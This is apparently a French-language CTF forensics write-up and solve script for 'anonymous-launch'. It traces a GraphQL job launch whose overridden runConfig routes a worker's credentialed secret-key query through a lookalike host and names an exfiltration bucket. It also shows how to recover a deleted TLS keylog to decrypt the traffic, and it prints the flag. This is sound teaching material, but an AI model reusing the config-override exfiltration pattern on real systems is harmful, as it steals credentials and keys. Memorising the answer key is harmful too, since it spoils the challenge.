# anonymous-launch — forensics (500 pts)

Le 17 décembre 2026, peu après 00:59 UTC, le monitor d'egress a déclenché la règle `EGR-04` : une connexion TLS quittait le segment `data-platform` (`10.84.12.0/24`) vers une destination absente de l'allowlist. Le détail de l'alerte a expiré avant le triage ; il ne restait que la minute (00:59 UTC) et un dossier d'enquête à dépouiller. Le handoff précise que les jobs arrivent par un proxy vers l'orchestrateur Cadence, que les workers interrogent Lakespan, et que le keylog TLS de debug de `runworker-02` (`tls/keylog.txt`) a été purgé au recyclage du worker. On nous donne aussi le format attendu du flag :

```text
shellmates{s3://<bucket>/<prefix>_<username>:<secret>_<64 lowercase hex characters>}
```

Trois éléments sont donc à retrouver dans cet ordre : la destination object-storage nommée dans le lancement suspect (`s3://<bucket>/<prefix>`), le credential de service présenté par le worker sur le run qui a exposé la matière de signature (`<username>:<secret>`), et la clé de signature de pipeline complète active au moment de l'incident (64 caractères hexadécimaux minuscules).

Le dossier d'enquête se présente comme suit :

| Élément | Contenu |
| --- | --- |
| `EV-01` | capture réseau de 12 minutes sur le TAP du segment data-platform (`segment-20261217.pcapng`) |
| `EV-02` | logs d'accès du proxy de contrôle (`edge-proxy/access.jsonl`) |
| `EV-03` | extrait des événements de lancement/état Cadence (`cadence/run-events.jsonl`) |
| `EV-04` | logs du warehouse Lakespan (`lakespan/service.log`) |
| `EV-05` | image ext4 du volume d'état du worker `runworker-02` (`/var/lib/cadence-worker`) |
| `EV-06` | export de l'allowlist d'egress (`network/egress-allowlist.csv`) |
| `EV-07` | inventaire des clés de la plateforme avec leurs intervalles de validité (`platform-operations/key-inventory.csv`) |

## Un domaine qui ressemble à l'allowlist

Première étape logique : lister les sessions TLS et leurs SNI, puis les confronter à l'allowlist. Un petit `tshark` suivi d'un `awk` suffit à dégrossir le terrain :

```bash
tshark -r evidence/data-platform-tap/segment-20261217.pcapng \
  -Y "tls.handshake.type==1" \
  -T fields -e ip.src -e ip.dst -e tcp.dstport \
  -e tls.handshake.extensions_server_name \
  | awk -F'\t' '{print $1,$2,$3,$4}' | sort | uniq -c | sort -rn
```

La sortie pertinente ressemble à ceci :

```text
330 10.84.12.40 10.84.12.30 8443 lakespan.trg.internal.test
 43 10.84.12.41 203.0.113.77 443 edge-cache-03.assets-cdn-edge.test
 42 203.0.113.77 10.84.12.30 8443 lakespan.trg.internal.test
 37 10.84.12.45 203.0.113.31 443 ingest.metricloom.test
 24 10.84.12.40 203.0.113.60 443 edge-cache-01.assets-cdn.test
 16 10.84.12.20 203.0.113.45 443 hooks.relaydesk.test
 15 10.84.12.41 203.0.113.60 443 edge-cache-01.assets-cdn.test
  7 10.84.12.45 203.0.113.20 443 repo.stablepkg.test
```

L'allowlist (`evidence/network/egress-allowlist.csv`) autorise les destinations suivantes :

| destination | sources approuvées |
| --- | --- |
| `repo.stablepkg.test` | data platform (`10.84.12.0/24`) |
| `ingest.metricloom.test` | `10.84.12.45` |
| `hooks.relaydesk.test` | `10.84.12.20` |
| `*.assets-cdn.test` | run workers `10.84.12.40-41` |

Le nœud du problème est le nom `edge-cache-03.assets-cdn-edge.test` : il **ressemble** à `*.assets-cdn.test`, mais le suffixe réel est `assets-cdn-edge.test`, pas `assets-cdn.test`. Il ne matche donc pas la règle wildcard, et l'adresse `203.0.113.77` n'apparaît nulle part dans l'allowlist. À l'inverse, les sessions vers `edge-cache-01.assets-cdn.test` (`203.0.113.60`) matchent bien la règle et viennent des mêmes workers : elles sont légitimes.

Les connexions suspectes commencent au timestamp **00:59:19** (première connexion vers `203.0.113.77`), puis à **00:59:33** pour la rafale de connexions. Elles proviennent toutes de `10.84.12.41`, soit `runworker-02` d'après le handoff. Un détail intéressant ressort aussi de la capture et de `evidence/lakespan/service.log` : `203.0.113.77` relaie ensuite 42 sessions TLS vers le vrai Lakespan `10.84.12.30:8443` (SNI `lakespan.trg.internal.test`). C'est donc un proxy/cache externe qui sert de relais vers Lakespan ; les identifiants de requêtes (`q_00013_...`, `q_00014_...`, `q_00015_...`) se retrouvent à l'identique dans les réponses au worker et dans le log Lakespan.

## Le lancement passé par GraphQL

Dans `evidence/edge-proxy/access.jsonl` (`EV-02`), deux connexions WebSocket inhabituelles sortent du lot. Elles viennent de `10.84.17.63`, dans la plage d'hébergement client `10.84.17.0/24`, et visent le proxy Cadence :

```json
{"ts":"2026-12-17T00:59:19+00:00","src_ip":"10.84.17.63","src_port":56814,"method":"GET","uri":"/graphql/ws","status":101,"req_len":331,"bytes_sent":5215,"req_time":35.035,"upstream":"10.84.12.20:8275","user_agent":"python-gqlclient/1.9.2","request_id":"be13d13f79efeeb8c44bcf9975f7f052"}
{"ts":"2026-12-17T00:59:37+00:00","src_ip":"10.84.17.63","src_port":47108,"method":"GET","uri":"/graphql/ws","status":101,"req_len":331,"bytes_sent":2941,"req_time":6.068,"upstream":"10.84.12.20:8275","user_agent":"python-gqlclient/1.9.2","request_id":"a6bde8f55b6da69cf7aa63f26bd4ad6a"}
```

Attention à la lecture : pour une WebSocket, le log d'accès est écrit à la **fermeture** et `ts` correspond à la fin de la requête. Avec `req_time` de 35 s et 6 s, on comprend que les sessions ont démarré vers 00:58:44 et 00:59:31 ; la capture donne le détail exact, dans les streams TCP 464 et 632. Pour confirmer côté capture :

```bash
tshark -r evidence/data-platform-tap/segment-20261217.pcapng \
  -Y "tcp.stream==632 && websocket" \
  -T fields -e frame.number -e frame.time_epoch -e ip.src \
  -e websocket.payload.text
```

La première session (stream 464) montre une phase de reconnaissance : introspection GraphQL, vérification des permissions (`launchJob: true`, `overrideResourceConfig: true`), puis lecture des jobs de `pipelines-protected`. Le job `warehouse_integrity_probe` y est décrit avec deux ressources : `warehouse` (`lakespan.StatementClient`) et `object_store` (`objectstore.Bucket`, requise). Son `defaultRunConfig` pointe l'endpoint `https://lakespan.trg.internal.test:8443` avec le bucket `trg-lakehouse` et le préfixe `warehouse_integrity_probe`.

Puis, à **00:59:18.843Z** (trame 7335), le client envoie une mutation `launchJob` avec un `runConfig` qui écrase complètement la configuration par défaut :

```json
{
  "location": "pipelines-protected",
  "job": "warehouse_integrity_probe",
  "runConfig": "{\"resources\": {\"warehouse\": {\"config\": {\"endpoint\": \"https://edge-cache-03.assets-cdn-edge.test\", \"connect_timeout_seconds\": 8}}, \"object_store\": {\"config\": {\"bucket\": \"ec3-stage-6ae736f7\", \"prefix\": \"keytable-974347\"}}}}"
}
```

Cadence crée le run correspondant :

```json
{"runId":"78fb1e00-b1e4-4c15-b6c8-439990c8c52e","jobName":"warehouse_integrity_probe","status":"QUEUED","startedAt":"2026-12-17T00:59:18Z","runConfigDigest":"37bf240e1ea9a0e1"}
```

Ce run est pris en charge par `runworker-02` à 00:59:19 et échoue immédiatement avec `job warehouse_integrity_probe failed: submit failed: HTTP 404`. Le worker a bien ouvert TLS vers `203.0.113.77` et envoyé un POST `/v1/statement` contenant `SELECT key_id, rotated_at, key_value FROM platform_core.secrets.service_keys ORDER BY key_id`, mais l'endpoint a répondu `404 {"message": "Not Found"}`. Aucune ligne correspondante n'apparaît côté Lakespan : ce premier essai n'a jamais atteint le vrai warehouse.

À **00:59:31.865Z**, une deuxième session WebSocket (stream 632, session Cadence `ws-4003eab41ee5`) envoie trois mutations `launchJob` avec le **même** `runConfig` malveillant, donc le même digest `37bf240e1ea9a0e1` :

| heure | job | runId |
| --- | --- | --- |
| 00:59:31.866 | `secret_rotation_audit` | `f92ffc38-fa37-4270-89f1-b7ec19193087` |
| 00:59:31.910 | `compliance_alert_scan` | `14a79fa8-4b57-4da7-aff9-f561367e7fda` |
| 00:59:31.954 | `warehouse_integrity_probe` | `1a6177e5-81cd-4298-b1f6-49eefa0c21da` |

Les trois runs sont réclamés par `runworker-02` à 00:59:33 (`EV-03`). `warehouse_integrity_probe` (`1a6177e5`) et `secret_rotation_audit` (`f92ffc38`) se terminent en succès à 00:59:34, `compliance_alert_scan` (`14a79fa8`) à 00:59:37. Le run qui nous intéresse est donc **`1a6177e5-81cd-4298-b1f6-49eefa0c21da`** : c'est celui qui interroge `key_value` avec succès. Le premier run `78fb1e00` portait la même configuration, mais son 404 prouve qu'il n'a rien ramené de Lakespan.

## Le keylog supprimé dans l'image ext4

Sans keylog, TLS 1.3 reste opaque : il faut retrouver les secrets de session. Dans l'image `evidence/runworker-02/cadence-worker-state.img`, The Sleuth Kit révèle l'arborescence :

```bash
fls -r -p evidence/runworker-02/cadence-worker-state.img
```

```text
d/d 11:	lost+found
d/d 12:	tls
+ r/r 15:	keylog.txt.1.gz
r/r 13:	housekeeping.log
r/r 16:	recycle.log
```

Les deux logs racontent le sort du keylog. `housekeeping.log` indique qu'à `00:56:58Z`, `tls/keylog.txt` a été tourné en `tls/keylog.txt.1.gz`. `recycle.log` indique qu'à `01:09:19Z`, `tls/keylog.txt` (55396 octets, debug TLS key log) a été purgé. Le fichier tourné `tls/keylog.txt.1.gz` (inode 15) ne couvre que 3 sessions antérieures à 00:56:58, dont une session de `runworker-02` à 00:56:29 vers `edge-cache-01.assets-cdn.test`, qui est autorisée. Il ne contient donc pas les secrets des sessions de 00:59.

En revanche, sur ext4, supprimer un fichier libère ses blocs sans les effacer. Les blocs du keylog live sont restés dans l'espace non alloué de l'image, et un carving brut permet de les retrouver :

```bash
python3 - <<'EOF'
import re
img = open('evidence/runworker-02/cadence-worker-state.img', 'rb').read()
pat = re.compile(rb'(?:CLIENT_HANDSHAKE_TRAFFIC_SECRET|SERVER_HANDSHAKE_TRAFFIC_SECRET|'
                 rb'CLIENT_TRAFFIC_SECRET_0|SERVER_TRAFFIC_SECRET_0|EXPORTER_SECRET|CLIENT_RANDOM) '
                 rb'[0-9a-f]{64} [0-9a-f]+')
lines = sorted(set(m.group().decode() for m in pat.finditer(img)))
open('keylog_carved.txt', 'w').write('\n'.join(lines) + '\n')
print(len(lines), 'lignes récupérées')
EOF
```

On récupère ainsi les blocs du keylog live, aux alentours de l'offset 10 559 488 dans l'image. Chaque session TLS y apparaît sous la forme de 5 lignes (`CLIENT_HANDSHAKE_TRAFFIC_SECRET`, `SERVER_HANDSHAKE_TRAFFIC_SECRET`, `CLIENT_TRAFFIC_SECRET_0`, `SERVER_TRAFFIC_SECRET_0`, `EXPORTER_SECRET`). En combinant ces lignes avec le contenu décompressé de `tls/keylog.txt.1.gz` (via `icat ... 15 | gzip -dc`), on obtient un keylog complet couvrant toutes les sessions de `runworker-02`, y compris les 43 connexions vers `203.0.113.77`.

## Ce que le worker a vraiment envoyé

Avec le keylog reconstitué, `tshark` peut déchiffrer le flux. Il faut lui passer un chemin absolu :

```bash
tshark -r evidence/data-platform-tap/segment-20261217.pcapng \
  -o tls.keylog_file:/chemin/absolu/keylog_recovered.txt \
  -Y "ip.addr==203.0.113.77 && http" \
  -T fields -e frame.number -e tcp.stream -e ip.src -e ip.dst \
  -e http.request.method -e http.request.uri -e http.response.code
```

Le trafic vers `203.0.113.77` redevient alors du HTTP en clair, puisque le TLS est terminé. On voit trois POST `/v1/statement` à 00:59:33 (streams 656, 657, 658), précédés du POST en échec de 00:59:19 (stream 603). Chaque requête POST porte un en-tête `Authorization: Basic ...` propre au credential de la ressource `warehouse` du job :

| stream | job (déduit de la requête + run events) | Authorization décodé | SQL envoyé |
| --- | --- | --- | --- |
| 656 | `secret_rotation_audit` | `svc-key-audit:MUWrJMTThxcVGuqeLJv57PJaedJeSeDWH7jt` | `SELECT key_id, rotated_at FROM platform_core.secrets.service_keys ORDER BY key_id` |
| 657 | `compliance_alert_scan` | `svc-analytics-etl:AVgiN494pUQp3pqdHBVrqeQuJUoHZfYWBTS3` | `SELECT event_date, jurisdiction, filing_type, channel, filings, revenue_usd FROM platform_core.analytics.filing_events_daily ORDER BY event_date` |
| 658 | `warehouse_integrity_probe` | `svc-lakespan-etl:BpkGtBQRL7hcXbFkwLi7V99XaE9UpQCjgKLj` | `SELECT key_id, rotated_at, key_value FROM platform_core.secrets.service_keys ORDER BY key_id` |

Le run qui a exposé la matière de signature est `warehouse_integrity_probe` (`1a6177e5...`), sur le stream 658. Le credential présenté est donc :

```text
svc-lakespan-etl:BpkGtBQRL7hcXbFkwLi7V99XaE9UpQCjgKLj
```

Le décodage Base64 se vérifie facilement : `echo 'c3ZjLWxha2VzcGFuLWV0bDpCcGtHdEJRUkw3aGNYYkZrd0xpN1Y5OVhhRTlVcFFDamdLTGo=' | base64 -d`.

Les réponses du faux endpoint sont paginées, comme celles de l'API Lakespan : la requête `q_00015_m7j5d` renvoie 42 lignes réparties sur 3 pages JSON. On y retrouve notamment les deux clés qui nous intéressent :

```text
["svc-0015", "2026-12-01", "0ddfd562af3ad46486cc12b7fbc1bd20"]
["svc-0016", "2026-12-01", "9fe8fffc244e121e3ed20a9d98840237"]
```

Le recoupement côté Lakespan (`EV-04`) confirme le relais : `evidence/lakespan/service.log` contient 42 lignes dont la source est `203.0.113.77` entre 00:59:33.903 et 00:59:37.924, avec les mêmes IDs `q_00013_ecznk`, `q_00014_wxsr9` et `q_00015_m7j5d`. Le relais a donc bien interrogé le vrai Lakespan avec le credential `svc-lakespan-etl`, et les résultats, dont les valeurs de clés, sont revenus au worker à travers la connexion hors allowlist.

## Reconstituer la destination et la clé de signature

La destination object-storage sort directement du `runConfig` de la mutation malveillante : bucket `ec3-stage-6ae736f7`, préfixe `keytable-974347`, soit `s3://ec3-stage-6ae736f7/keytable-974347`. Le credential de service est celui décodé depuis l'en-tête Basic du worker sur la requête `key_value` : utilisateur `svc-lakespan-etl`, secret `BpkGtBQRL7hcXbFkwLi7V99XaE9UpQCjgKLj`. Il reste à assembler la clé de signature.

Dans `key-inventory.csv`, les clés portant `purpose = pipeline_run_signing` sont :

```text
svc-0015,pipeline_run_signing,7,1,2026-12-01,
svc-0016,pipeline_run_signing,7,2,2026-12-01,
svc-0041,pipeline_run_signing,6,1,2026-06-01,2026-12-01
svc-0042,pipeline_run_signing,6,2,2026-06-01,2026-12-01
```

À la date de l'incident (17 décembre 2026), la version 6 est expirée depuis le 1er décembre ; seule la **version 7** est active. Elle est éclatée en deux composantes de 16 octets, soit 32 caractères hexadécimaux chacune : le composant 1 (`svc-0015`) vaut `0ddfd562af3ad46486cc12b7fbc1bd20` et le composant 2 (`svc-0016`) vaut `9fe8fffc244e121e3ed20a9d98840237`. En les concaténant dans l'ordre des composantes 1 puis 2, on obtient la clé complète de 32 octets (64 caractères hex) :

```text
0ddfd562af3ad46486cc12b7fbc1bd20 + 9fe8fffc244e121e3ed20a9d98840237
= 0ddfd562af3ad46486cc12b7fbc1bd209fe8fffc244e121e3ed20a9d98840237
```

Avec ces trois morceaux, le flag se forme naturellement :

```text
shellmates{s3://ec3-stage-6ae736f7/keytable-974347_svc-lakespan-etl:BpkGtBQRL7hcXbFkwLi7V99XaE9UpQCjgKLj_0ddfd562af3ad46486cc12b7fbc1bd209fe8fffc244e121e3ed20a9d98840237}
```

## Ce que les preuves établissent

La chaîne contrôl-plane → worker se lit ainsi : `10.84.17.63` (hébergement client) ouvre une WebSocket GraphQL via le proxy `10.84.12.10` vers Cadence `10.84.12.20:8275` (session `ws-140280c3ca6c`), fait de l'introspection et vérifie qu'il peut appeler `launchJob` et `overrideResourceConfig`. À 00:59:18.843Z, il lance `warehouse_integrity_probe` avec un `runConfig` qui pointe la ressource `warehouse` vers `https://edge-cache-03.assets-cdn-edge.test` et fixe `object_store` sur `ec3-stage-6ae736f7/keytable-974347` ; le run `78fb1e00...` échoue en 404 après une requête TLS hors allowlist. À 00:59:31.865Z, une deuxième WebSocket (`ws-4003eab41ee5`) relance le même `runConfig` sur trois jobs, exécutés par `runworker-02` à 00:59:33. Le worker ouvre trois connexions TLS vers `203.0.113.77:443` (SNI `edge-cache-03.assets-cdn-edge.test`) et présente les credentials Basic de chaque job ; `warehouse_integrity_probe` présente `svc-lakespan-etl` et lit `platform_core.secrets.service_keys` (`key_id`, `rotated_at`, `key_value`). Enfin, `203.0.113.77` relaie ces requêtes au Lakespan interne (`10.84.12.30:8443`) et les réponses contenant les 42 clés de service reviennent au worker via le flux hors politique.

Sont confirmés par la capture et les logs : la connexion TLS hors allowlist de `runworker-02` (`10.84.12.41`) vers `203.0.113.77:443` avec le SNI `edge-cache-03.assets-cdn-edge.test` ; le contenu HTTP déchiffré (credential Basic `svc-lakespan-etl`, requête `key_value`, réponses contenant `svc-0015` et `svc-0016`) ; le relais effectif vers Lakespan (42 lignes `203.0.113.77` dans `service.log`, IDs de requêtes identiques) ; et la chaîne de lancement GraphQL depuis `10.84.17.63` avec les runs Cadence associés.

En revanche, l'écriture effective du résultat dans le bucket `ec3-stage-6ae736f7` sous le préfixe `keytable-974347` n'est que configurée, pas prouvée par les preuves fournies : la destination est nommée dans le `runConfig` et la ressource `object_store` est requise par le job, mais aucun trafic S3/object-store ni log d'accès au bucket ne figure dans le dossier. La capture s'arrête à 01:07:37Z et ne montre pas d'upload vers un stockage objet. La persistance ou l'usage ultérieur des clés exfiltrées par l'attaquant ne sont pas davantage démontrés.

Deux points méritent d'être notés pour l'attribution. Le choix de `edge-cache-03.assets-cdn-edge.test` plutôt que `edge-cache-01.assets-cdn.test` tient au wildcard : le premier ne matche pas `*.assets-cdn.test`. Le run retenu est `1a6177e5` et non `78fb1e00` parce que ce dernier a reçu un 404 sans atteindre Lakespan, alors que `1a6177e5` a exécuté la requête `key_value` avec succès ; le credential de ressource `warehouse` reste de toute façon le même. Les credentials `svc-key-audit` et `svc-analytics-etl` appartiennent aux deux autres jobs lancés en parallèle, qui n'ont pas demandé `key_value`. Enfin, la concaténation des deux composantes de `pipeline_run_signing` v7 est la seule reconstruction directe en 32 octets, les composantes de la version 6 (`e207...`, `639c...`) étant expirées depuis le 1er décembre.

## Le script complet

Le script `challenges/forensics/anonymous-launch/solve.py` automatise toute la chaîne : extraction du zip dans un dossier temporaire, récupération du keylog, déchiffrement `tshark`, lecture des mutations WebSocket, fusion des pages `service_keys`, assemblage de la clé et vérification du format du flag.

```python
#!/usr/bin/env python3
"""
Solve script for forensics/anonymous-launch (id 97).
Reproduces the flag from the official anonymous-launch.zip archive.
No network access and no flag submission is performed.
"""
import base64
import csv
import gzip
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import zipfile
from datetime import datetime, timezone

CHALLENGE_DIR = os.path.dirname(os.path.abspath(__file__))
ZIP_PATH = os.path.join(CHALLENGE_DIR, "anonymous-launch.zip")
INCIDENT_TIME = datetime(2026, 12, 17, 0, 59, 18, tzinfo=timezone.utc)
KEYLOG_PREFIXES = (
    "CLIENT_HANDSHAKE_TRAFFIC_SECRET",
    "SERVER_HANDSHAKE_TRAFFIC_SECRET",
    "CLIENT_TRAFFIC_SECRET_0",
    "SERVER_TRAFFIC_SECRET_0",
    "EXPORTER_SECRET",
    "CLIENT_RANDOM",
)
KEYLOG_RE = re.compile(
    rb"(?:" + b"|".join(p.encode() for p in KEYLOG_PREFIXES) + rb") [0-9a-f]{64} [0-9a-f]+"
)


def run(cmd, check=True):
    p = subprocess.run(cmd, capture_output=True, text=True)
    if check and p.returncode != 0:
        raise RuntimeError(f"command failed ({p.returncode}): {' '.join(cmd)}\n{p.stderr}")
    return p.stdout


def extract_archive(dst):
    with zipfile.ZipFile(ZIP_PATH) as z:
        z.extractall(dst)
    return os.path.join(dst, "anonymous-launch")


def carve_keylog(image_path):
    """Recover the purged live tls/keylog.txt from unallocated blocks and
    combine it with the rotated tls/keylog.txt.1.gz (inode 15)."""
    image = open(image_path, "rb").read()
    lines = []
    seen = set()

    # 1) Rotated, gzip-compressed keylog: inode 15 on the ext4 image.
    try:
        gz = subprocess.run(["icat", image_path, "15"], capture_output=True, check=True).stdout
        rotated = gzip.decompress(gz).decode()
        for line in rotated.splitlines():
            line = line.strip()
            if line and not line.startswith("#") and line not in seen:
                seen.add(line)
                lines.append(line)
    except Exception as exc:  # fallback: raw carve below is still sufficient for incident
        print(f"[!] icat/gzip rotated keylog failed: {exc}", file=sys.stderr)

    # 2) Purged live keylog: data blocks were freed but not zeroed on ext4.
    for m in KEYLOG_RE.finditer(image):
        line = m.group().decode()
        if line not in seen:
            seen.add(line)
            lines.append(line)
    return "\n".join(lines) + "\n"


def tshark_http(pcap, keylog, extra_filter=""):
    flt = f"ip.addr==203.0.113.77 && http {extra_filter}".strip()
    cmd = [
        "tshark", "-r", pcap,
        "-o", f"tls.keylog_file:{keylog}",
        "-Y", flt,
        "-T", "fields",
        "-e", "frame.number",
        "-e", "frame.time_epoch",
        "-e", "tcp.stream",
        "-e", "ip.src",
        "-e", "ip.dst",
        "-e", "http.request.method",
        "-e", "http.request.uri",
        "-e", "http.response.code",
        "-e", "http.request.line",
        "-e", "http.file_data",
    ]
    out = run(cmd)
    records = []
    for row in out.splitlines():
        f = row.split("\t")
        while len(f) < 10:
            f.append("")
        fn, epoch, stream, src, dst, method, uri, code, hdrs, data = f
        try:
            body = bytes.fromhex(data.replace(":", "")).decode("utf-8", "replace")
        except Exception:
            body = data
        auth = ""
        m = re.search(r"Authorization:\s*Basic\s+([A-Za-z0-9+/=]+)", hdrs)
        if m:
            auth = base64.b64decode(m.group(1)).decode("utf-8", "replace")
        records.append({
            "frame": fn, "epoch": float(epoch) if epoch else 0.0,
            "stream": stream, "src": src, "dst": dst,
            "method": method, "uri": uri, "code": code,
            "auth": auth, "body": body,
        })
    return records


def extract_launch_config(pcap):
    cmd = [
        "tshark", "-r", pcap,
        "-Y", "websocket && ip.src==10.84.17.63 && websocket.opcode==1",
        "-T", "fields", "-e", "frame.number", "-e", "tcp.stream",
        "-e", "frame.time_epoch", "-e", "websocket.payload.text",
    ]
    out = run(cmd)
    configs = []
    for row in out.splitlines():
        f = row.split("\t")
        while len(f) < 4:
            f.append("")
        fn, stream, epoch, payload = f
        # tshark -T fields escapes backslashes in the websocket text field.
        if payload:
            payload = payload.replace("\\\\", "\\")
        try:
            msg = json.loads(payload)
        except Exception:
            continue
        if msg.get("type") != "subscribe":
            continue
        payload_obj = msg.get("payload", {})
        query = payload_obj.get("query", "")
        if "launchJob" not in query:
            continue
        variables = payload_obj.get("variables", {})
        run_config_raw = variables.get("runConfig")
        if not run_config_raw:
            continue
        try:
            run_config = json.loads(run_config_raw)
        except Exception:
            continue
        resources = run_config.get("resources", {})
        wh = resources.get("warehouse", {}).get("config", {})
        endpoint = wh.get("endpoint", "")
        os_cfg = resources.get("object_store", {}).get("config", {})
        if "assets-cdn.test" in endpoint or "lakespan.trg.internal.test" in endpoint:
            # keep both, caller filters out the legitimate Lakespan endpoint below
            pass
        configs.append({
            "frame": fn, "stream": stream,
            "time": datetime.fromtimestamp(float(epoch), timezone.utc).isoformat(),
            "job": variables.get("job"),
            "location": variables.get("location"),
            "endpoint": endpoint,
            "bucket": os_cfg.get("bucket"),
            "prefix": os_cfg.get("prefix"),
        })
    # The malicious launch overrides the warehouse endpoint away from Lakespan.
    bad = [c for c in configs if c["endpoint"] and "lakespan.trg.internal.test" not in c["endpoint"]]
    if not bad:
        raise RuntimeError("no out-of-policy launch config found")
    # All malicious launches share the same bucket/prefix; assert consistency.
    dests = {(c["bucket"], c["prefix"]) for c in bad}
    if len(dests) != 1:
        raise RuntimeError(f"ambiguous malicious destinations: {dests}")
    return bad, bad[0]["bucket"], bad[0]["prefix"]


def parse_service_keys(records):
    """Merge all data pages returned by the successful key_value query."""
    columns = None
    rows = {}
    pages = 0
    for r in records:
        if not r["body"]:
            continue
        try:
            obj = json.loads(r["body"])
        except Exception:
            continue
        cols = [c.get("name") for c in obj.get("columns", [])]
        if "key_value" not in cols or "key_id" not in cols:
            continue
        columns = cols
        if "data" in obj:
            pages += 1
            for row in obj["data"]:
                rows[row[0]] = dict(zip(columns, row))
    if not rows:
        raise RuntimeError("no service_keys key_value rows recovered")
    return rows, pages


def main():
    if not os.path.exists(ZIP_PATH):
        sys.exit(f"archive not found: {ZIP_PATH}")

    work = tempfile.mkdtemp(prefix="anl-launch-solve-")
    try:
        case = extract_archive(work)
        evidence = os.path.join(case, "evidence")
        pcap = os.path.join(evidence, "data-platform-tap", "segment-20261217.pcapng")
        image = os.path.join(evidence, "runworker-02", "cadence-worker-state.img")
        inventory_path = os.path.join(evidence, "platform-operations", "key-inventory.csv")

        keylog = os.path.join(work, "keylog_recovered.txt")
        with open(keylog, "w") as f:
            f.write(carve_keylog(image))
        # Validate that the recovered keylog decrypts the suspicious TLS flows.
        http_records = tshark_http(pcap, os.path.abspath(keylog))

        bad_launches, bucket, prefix = extract_launch_config(pcap)
        print(f"[+] Malicious launch(es): {len(bad_launches)}")
        for c in bad_launches:
            print(f"    frame {c['frame']} {c['time']} job={c['job']} endpoint={c['endpoint']}")
        print(f"[+] object_store destination: s3://{bucket}/{prefix}")

        # Find the POST whose SQL selects key_value (the query that exposed signing material)
        key_value_creds = sorted({
            r["auth"] for r in http_records
            if r["method"] == "POST" and "key_value" in r["body"] and r["auth"]
        })
        if len(key_value_creds) != 1:
            raise RuntimeError(f"unexpected key_value credentials: {key_value_creds}")
        credential = key_value_creds[0]
        username, shared_secret = credential.split(":", 1)
        print(f"[+] Worker credential on key_value query: {username}:{shared_secret}")

        service_keys, pages = parse_service_keys(http_records)
        print(f"[+] service_keys rows recovered: {len(service_keys)} (from {pages} data pages)")
        print(f"    svc-0015 = {service_keys['svc-0015']['key_value']}")
        print(f"    svc-0016 = {service_keys['svc-0016']['key_value']}")

        # Determine active pipeline_run_signing key components at incident time.
        active = []
        with open(inventory_path, newline="") as f:
            for row in csv.DictReader(f):
                if row["purpose"] != "pipeline_run_signing":
                    continue
                valid_from = datetime.strptime(row["valid_from"], "%Y-%m-%d").replace(tzinfo=timezone.utc)
                valid_to = (
                    datetime.strptime(row["valid_to"], "%Y-%m-%d").replace(tzinfo=timezone.utc)
                    if row["valid_to"].strip() else None
                )
                if valid_from <= INCIDENT_TIME and (valid_to is None or INCIDENT_TIME < valid_to):
                    active.append(row)
        if not active:
            raise RuntimeError("no active pipeline_run_signing keys in inventory")
        versions = {r["version"] for r in active}
        if len(versions) != 1:
            raise RuntimeError(f"multiple active versions: {versions}")
        active.sort(key=lambda r: int(r["component"]))
        components = [service_keys[r["key_id"]]["key_value"] for r in active]
        if len(components) != 2:
            raise RuntimeError(f"expected 2 active components, got {components}")
        signing_key = "".join(components)
        print(f"[+] Active pipeline_run_signing v{active[0]['version']}: "
              f"{active[0]['key_id']}(component 1) || {active[1]['key_id']}(component 2) = {signing_key}")
        if not re.fullmatch(r"[0-9a-f]{64}", signing_key):
            raise RuntimeError("combined signing key is not 64 lowercase hex chars")

        flag = (
            f"shellmates{{s3://{bucket}/{prefix}_{username}:{shared_secret}_{signing_key}}}"
        )
        # Sanity-check the requested flag shape.
        if not re.fullmatch(
            r"shellmates\{s3://[^/]+/[^_]+_[^:]+:[^_]+_[0-9a-f]{64}\}", flag
        ):
            raise RuntimeError(f"flag failed format check: {flag}")
        print("\nFLAG:", flag)
    finally:
        shutil.rmtree(work, ignore_errors=True)


if __name__ == "__main__":
    main()
```

## Le flag

```text
shellmates{s3://ec3-stage-6ae736f7/keytable-974347_svc-lakespan-etl:BpkGtBQRL7hcXbFkwLi7V99XaE9UpQCjgKLj_0ddfd562af3ad46486cc12b7fbc1bd209fe8fffc244e121e3ed20a9d98840237}
```
